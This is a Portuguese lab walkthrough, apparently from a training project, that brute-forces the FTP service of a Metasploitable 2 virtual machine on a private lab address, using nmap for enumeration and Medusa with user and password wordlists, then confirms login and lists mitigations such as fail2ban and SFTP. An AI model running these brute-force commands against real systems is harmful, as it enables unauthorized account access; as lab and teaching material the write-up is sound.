# 03 — Cenário 1: Força bruta em FTP

**Alvo:** serviço FTP (porta 21) do Metasploitable 2, um FTP antigo com potencial falha de segurança.

## Passo 1 — Enumeração com Nmap
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
| Flag | Significado |
|---|---|
| `-sV` | Detecta a **versão** do serviço em cada porta |
| `-p 21,22,80,445,139` | Portas comuns: FTP(21), SSH(22), HTTP(80), SMB(139/445) |

Saída esperada: portas abertas com versões → confirma a superfície de ataque e que o FTP está ativo.

## Passo 2 — Testar o serviço FTP
```bash
ftp 192.168.56.101
```
O servidor aceita conexão; em tese não temos credenciais. É o que o brute force vai resolver.

## Passo 3 — Wordlists
`wordlists/usuarios.txt` e `wordlists/senhas.txt` — texto simples, um valor por linha.

## Passo 4 — Medusa contra o FTP
```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 6
```
| Flag | Significado |
|---|---|
| `-h` | IP do alvo |
| `-U` / `-P` | Arquivo de usuários / de senhas |
| `-M ftp` | Módulo do protocolo FTP |
| `-t 6` | 6 threads simultâneas (mais velocidade) |

**Resultado (meu lab):** mensagem **SUCCESS** para uma combinação válida; o Medusa também lista todas as tentativas.

> Preencha com o valor exato do seu print:
> - Usuário encontrado: `________`
> - Senha encontrada: `________`

## Passo 5 — Validar acesso remoto
```bash
ftp 192.168.56.101
# login com a credencial descoberta → acesso confirmado
```

## Vulnerabilidade e mitigação (resumo)
- **Causa raiz:** senha fraca/padrão + serviço sem limite de tentativas + FTP em texto claro.
- **Mitigação:** senha forte, `fail2ban`/lockout, migrar para **SFTP/FTPS**, desativar FTP legado. (Completo em `06-mitigacoes.md`.)
